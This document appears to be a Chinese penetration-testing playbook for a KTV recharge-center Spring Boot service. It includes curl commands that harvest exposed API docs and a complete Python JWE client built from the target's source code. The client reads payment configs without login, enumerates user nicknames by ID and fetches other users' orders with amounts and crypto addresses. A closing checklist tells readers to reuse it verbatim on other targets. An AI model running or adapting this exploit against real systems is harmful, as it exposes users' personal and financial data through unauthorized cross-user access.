# KTV 官网充值中心（Spring Boot /service）非预期文档面 + 源码协议 JWE 零登录读取
# 适用：KTV/自研充值中心类 Spring Boot 服务，context path 常见 /service，非标端口直连
# 依赖：pip install cryptography
# 覆盖：api-docs/doc.html 暴露、充值配置读取、按 infoId 枚举用户昵称、按 infoId+订单号读跨用户订单

## 1) 文档面（零凭据，只读）
curl -sS --noproxy '*' -A 'curl/8.0' \
  -o apidocs.json -w '%{http_code} %{size_download} %{content_type}\n' \
  http://<IP>:<PORT>/service/v3/api-docs

python3 - <<'EOF'
import json
d=json.load(open('apidocs.json'))
paths=d.get('paths',{}); schemas=d.get('components',{}).get('schemas',{})
print('paths=%d schemas=%d' % (len(paths), len(schemas)))
for p in sorted(paths):
    if 'recharge-center' in p or 'withdraw' in p or 'wallet' in p:
        print(' ', p, list(paths[p].keys()))
EOF
# 本例实测：200 / 448148B / application/json；paths=234 schemas=494
# 关键字段：/api/website/recharge-center/*、/api/mine/v1/withdraw*、paymentAddress、chainTransferAddress

curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  http://<IP>:<PORT>/service/doc.html      # 期望 200 knife4j UI

# 阴性对照：证明不是整站无防护（文档面是配置遗漏）
curl -sS --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  http://<IP>:<PORT>/service/actuator/env   # 期望 400 42B：缺少签名头或未登录
curl -sS --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  http://<IP>:<PORT>/service/api/mine/v1/user-info   # 期望 400「缺少签名头或登录令牌」

## 2) JWE 信封客户端（照源码 ApiSecurityFilter / JweCryptoService 协议实现）
##    服务端公钥来源：目标源码仓 security/api-server-public.pem（公钥，非私钥/非凭据）
##    客户端密钥对完全自建，服务端通过 X-Client-Jwk 接受并用于加密响应

jwe_client.py ————————————————————————————————
import base64, json, os, time, sys, uuid
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import urllib.request, urllib.error

BASE = "http://<IP>:<PORT>"
SERVER_PUB = "./api-server-public.pem"     # 目标公开的服务端公钥

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def ub64(s): return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

CLIENT_KEY = rsa.generate_private_key(public_exponent=65537, key_size=2048)
nums = CLIENT_KEY.public_key().public_numbers()
def i2b(i):
    l = (i.bit_length() + 7) // 8
    return i.to_bytes(l, 'big')
jwk = {"kty": "RSA", "n": b64u(i2b(nums.n)), "e": b64u(i2b(nums.e)),
       "kid": "artx-" + uuid.uuid4().hex[:8]}
XJWK = b64u(json.dumps(jwk, separators=(',', ':')).encode())
KID = jwk["kid"]

spub = serialization.load_pem_public_key(open(SERVER_PUB, 'rb').read())

def encrypt(payload: bytes) -> str:
    hdr = {"alg": "RSA-OAEP-256", "enc": "A256GCM", "kid": "server-key-<按源码填写>"}
    ph = b64u(json.dumps(hdr, separators=(',', ':')).encode())
    cek = AESGCM.generate_key(bit_length=256); iv = os.urandom(12)
    ek = spub.encrypt(cek, padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                                        algorithm=hashes.SHA256(), label=None))
    ct_tag = AESGCM(cek).encrypt(iv, payload, ph.encode())
    ct, tag = ct_tag[:-16], ct_tag[-16:]
    return '.'.join([ph, b64u(ek), b64u(iv), b64u(ct), b64u(tag)])

def decrypt(tok: str) -> str:
    h, ek, iv, ct, tag = tok.split('.')
    cek = CLIENT_KEY.decrypt(ub64(ek), padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                                                    algorithm=hashes.SHA256(), label=None))
    pt = AESGCM(cek).decrypt(ub64(iv), ub64(ct) + ub64(tag), h.encode())
    return pt.decode('utf-8', 'replace')

def call(method, path, data=None, timeout=20):
    env = {"ts": int(time.time() * 1000), "nonce": uuid.uuid4().hex,
           "path": path, "method": method, "data": data if data is not None else {}}
    body = encrypt(json.dumps(env, separators=(',', ':')).encode())
    req = urllib.request.Request(BASE + "/service" + path, data=body.encode(), method=method,
        headers={"Content-Type": "text/plain;charset=UTF-8",
                 "X-Client-Jwk": XJWK, "X-Client-Key-Id": KID,
                 "User-Agent": "curl/8.0"})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        raw, code = r.read().decode('utf-8', 'replace'), r.status
    except urllib.error.HTTPError as e:
        raw, code = e.read().decode('utf-8', 'replace'), e.code
    try:
        dec = decrypt(raw)
    except Exception as e:
        dec = "<decrypt failed: %s> raw=%s" % (e, raw[:120])
    return code, dec

if __name__ == "__main__":
    method, path = sys.argv[1], sys.argv[2]
    data = json.loads(sys.argv[3]) if len(sys.argv) > 3 else {}
    c, d = call(method, path, data)
    print("HTTP", c); print(d[:6000])
————————————————————————————————————————————

## 3) 只读验证（选免签名只读接口，勿碰写/资金接口）
# 3.1 充值/提现汇率与限额
python3 jwe_client.py POST /api/website/recharge-center/v1/wallet-finance-config '{}'
# 本例解密后：{"code":200,"data":{"coinRechargeRate":{"rate":70,"usdt":1},
#   "incomeWithdrawRate":{"rate":70,"usdt":1},"rechargeAmountLimit":{"min":10,"max":50000},
#   "withdrawalAmountLimit":{"min":10,"max":5000},"rechargeFeeRate":1,"withdrawalFeeRate":1}}

# 3.2 活动档位
python3 jwe_client.py POST /api/website/recharge-center/v1/recharge-bonus-config '{}'

# 3.3 任意 infoId → 用户昵称（跨用户枚举，无任何登录态）
python3 jwe_client.py POST /api/website/recharge-center/v1/search-info-id '{"infoId":"U100001"}'
# 本例：{"code":200,"data":{"infoId":"U100001","nickname":"<昵称>"}}
# 换个 infoId 仍返回对应昵称 ⇒ 枚举成立（infoId 可从订单号前缀、活动页、分享链接侧信道收集）

# 3.4 按 infoId + 订单号读他人订单（金额 / 状态 / 链上收款地址）
python3 jwe_client.py POST /api/website/recharge-center/v1/recharge-order-detail \
  '{"infoId":"<infoId>","orderNumber":"CZ2026111805251524312743951339520"}'
# 本例：{"code":200,"data":{"rechargeAmountUsdt":10.0,"rechargeAmountCoin":700.0,
#   "orderTotalAmount":10.1,"orderState":3,"chainTransferAddress":"<TRC20地址>"}}
# 与生产库同订单逐值一致 ⇒ 非 mock/缓存，是真实业务数据

# 红线：/api/mine/v1/withdraw* 与「创建充值单」属写/资金动作，
#       仅从 api-docs 取证其存在与字段，不要实际调用。

## 4) 判断要点
# - JWE 只是传输层保护，不是鉴权：kid 与客户端 JWK 均由客户端提供，服务端照单接受。
# - 免签名/免登录豁免面由 ApiSecurityFilter 的 sign-exclude-paths 白名单决定，配置遗漏即
#   形成"匿名可读业务配置 + 跨用户读订单 + 用户昵称枚举"。
# - 文档暴露与业务读取是两条独立证据：前者是配置面，后者证明影响。
# - 若 application-prod.yml 里 springdoc.enabled=false 而线上仍 200，说明实例跑在 dev/test profile，
#   这类环境往往同时放宽了白名单——优先在该实例上测业务接口。

## 5) 复用清单（换目标照抄）
# 1. GET <base>/service/v3/api-docs 拿全量路径 → grep recharge-center|withdraw|wallet|config
# 2. 取 service 仓 security/api-server-public.pem（或网关配置内的服务端公钥）
# 3. 自建 RSA 2048，跑 jwe_client.py 打只读接口
# 4. 先 wallet-finance-config 定性（有没有白名单放行），再 search-info-id / 任意 order 类接口证影响
# 5. 证据留三样：api-docs 的 status+size+paths 数、解密后的业务 JSON、无 token 的 /api/mine/v1/user-info 400 对照